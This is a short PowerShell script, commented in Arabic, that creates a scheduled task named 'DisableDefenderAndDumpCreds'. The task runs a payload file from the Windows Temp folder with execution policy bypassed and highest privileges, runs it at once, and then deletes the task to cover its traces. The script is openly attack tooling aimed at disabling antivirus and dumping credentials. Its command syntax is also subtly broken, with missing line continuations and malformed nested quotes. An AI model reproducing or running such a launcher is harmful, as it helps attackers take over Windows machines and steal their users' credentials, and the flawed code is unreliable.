# ------------------------------------------------------------
#  setup.ps1 – إنشاء مهمة مجدولة لتشغيل payload.ps1
# ------------------------------------------------------------
$PayloadPath = "C:\Windows\Temp\payload.ps1"

# إذا لم يكن الملف موجودًا، يمكن نسخ محتواه من مصدر موثوق
# Copy-Item "C:\Source\payload.ps1" $PayloadPath -Force

$TaskName = "DisableDefenderAndDumpCreds"

# إنشاء المهمة
schtasks.exe /Create 
    /SC ONCE 
    /TN $TaskName 
    /TR "powershell.exe -ExecutionPolicy Bypass -File "$PayloadPath"" 
    /ST 00:00 
    /RL HIGHEST 
    /F

# تشغيل المهمة فورًا
schtasks.exe /Run /TN $TaskName

# حذف المهمة بعد 5 ثوانٍ (يُعطي وقتًا كافيًا للتنفيذ)
Start-Sleep -Seconds 5
schtasks.exe /Delete /TN $TaskName /F